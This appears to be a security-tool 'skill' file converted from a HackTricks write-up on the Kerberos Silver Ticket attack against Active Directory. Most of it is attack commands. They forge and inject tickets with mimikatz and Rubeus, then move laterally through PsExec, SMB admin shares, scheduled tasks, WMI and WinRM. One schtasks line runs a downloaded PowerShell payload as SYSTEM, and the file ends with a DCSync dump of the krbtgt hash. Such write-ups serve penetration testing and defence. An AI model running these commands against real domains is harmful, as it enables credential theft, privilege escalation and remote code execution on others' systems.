---
id: challenge-silver-ticket-79a7a9
name: Silver Ticket
description: The Silver Ticket attack involves the exploitation of service tickets in Active Directory (AD) environments. This method relies on acquiring the NTLM hash of a service account, such as a computer account, to forge a Ticket Granting Service (TGS) ticket. With this forged ticket, an attacker can access specific services on the network, impersonating any user, typically aiming for administrative privileges. It's emphasized that using AES keys for forging tickets is more secure and less detectable. For ticket crafting, different tools are employed based on the operating system:
category: crypto
triggers: [silver ticket, aes, unknown, silver, ticket]
tools: [python, file]
artifacts: [.txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: shishirsub10-hacktricks-611e53d8093d
source_type: challenge
version: 1.0.0
level: technique
depends_on: [crypto-category-overview]
references: [skill:crypto-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
optional_tools: [impacket]
---
# Silver Ticket

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-611e53d8093d.json` (`TECH-AC02E20879C9B417`)
**Source validation:** `imported`

## When to use

- Silver Ticket
- aes
- Unknown

## Steps

### 1. On Windows

The CIFS service is highlighted as a common target for accessing the victim's file system, but other services like HOST and RPCSS can also be exploited for tasks and WMI queries.

```bash
# Create the ticket
mimikatz.exe "kerberos::golden /domain: /sid: /rc4: /user: /service: /target:"

# Inject the ticket
mimikatz.exe "kerberos::ptt "
.\Rubeus.exe ptt /ticket:

# Obtain a shell
.\PsExec.exe -accepteula \\ cmd
```

### 2. CIFS

With this ticket you will be able to access the C$ and ADMIN$ folder via SMB (if they are exposed) and copy files to a part of the remote filesystem just doing something like: You will also be able to obtain a shell inside the host or execute arbitrary commands using psexec: {% content-ref url="../lateral-movement/psexec-and-winexec.md" %} psexec-and-winexec.md {% endcontent-ref %}

```bash
dir \\vulnerable.computer\C$
dir \\vulnerable.computer\ADMIN$
copy afile.txt \\vulnerable.computer\C$\Windows\Temp
```

### 3. HOST

With this permission you can generate scheduled tasks in remote computers and execute arbitrary commands:

```bash
#Check you have permissions to use schtasks over a remote server
schtasks /S some.vuln.pc
#Create scheduled task, first for exe execution, second for powershell reverse shell download
schtasks /create /S some.vuln.pc /SC weekly /RU "NT Authority\System" /TN "SomeTaskName" /TR "C:\path\to\executable.exe"
schtasks /create /S some.vuln.pc /SC Weekly /RU "NT Authority\SYSTEM" /TN "SomeTaskName" /TR "powershell.exe -c 'iex (New-Object Net.WebClient).DownloadString(''http://{target_ip}:8080/pc.ps1''')'"
#Check it was successfully created
schtasks /query /S some.vuln.pc
#Run created schtask now
schtasks /Run /S mcorp-dc.moneycorp.local /TN "SomeTaskName"
```

### 4. HOST + RPCSS

With these tickets you can execute WMI in the victim system: Find more information about wmiexec in the following page: {% content-ref url="../lateral-movement/wmicexec.md" %} wmicexec.md {% endcontent-ref %}

```bash
#Check you have enough privileges
Invoke-WmiMethod -class win32_operatingsystem -ComputerName remote.computer.local
#Execute code
Invoke-WmiMethod win32_process -ComputerName $Computer -name create -argumentlist "$RunCommand"

#You can also use wmic
wmic remote.computer.local list full /format:list
```

### 5. HOST + WSMAN (WINRM)

With winrm access over a computer you can access it and even get a PowerShell: Check the following page to learn more ways to connect with a remote host using winrm: {% content-ref url="../lateral-movement/winrm.md" %} winrm.md {% endcontent-ref %} {% hint style="warning" %} Note that winrm must be active and listening on the remote computer to access it. {% endhint %}

```bash
New-PSSession -Name PSC -ComputerName the.computer.name; Enter-PSSession PSC
```

### 6. LDAP

With this privilege you can dump the DC database using DCSync: Learn more about DCSync in the following page:

**Expected:** mimikatz(commandline) # lsadump::dcsync /dc:pcdc.domain.local /domain:domain.local /user:krbtgt

## Placeholders to review

`ADMIN`, `SYSTEM`, `PSC`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
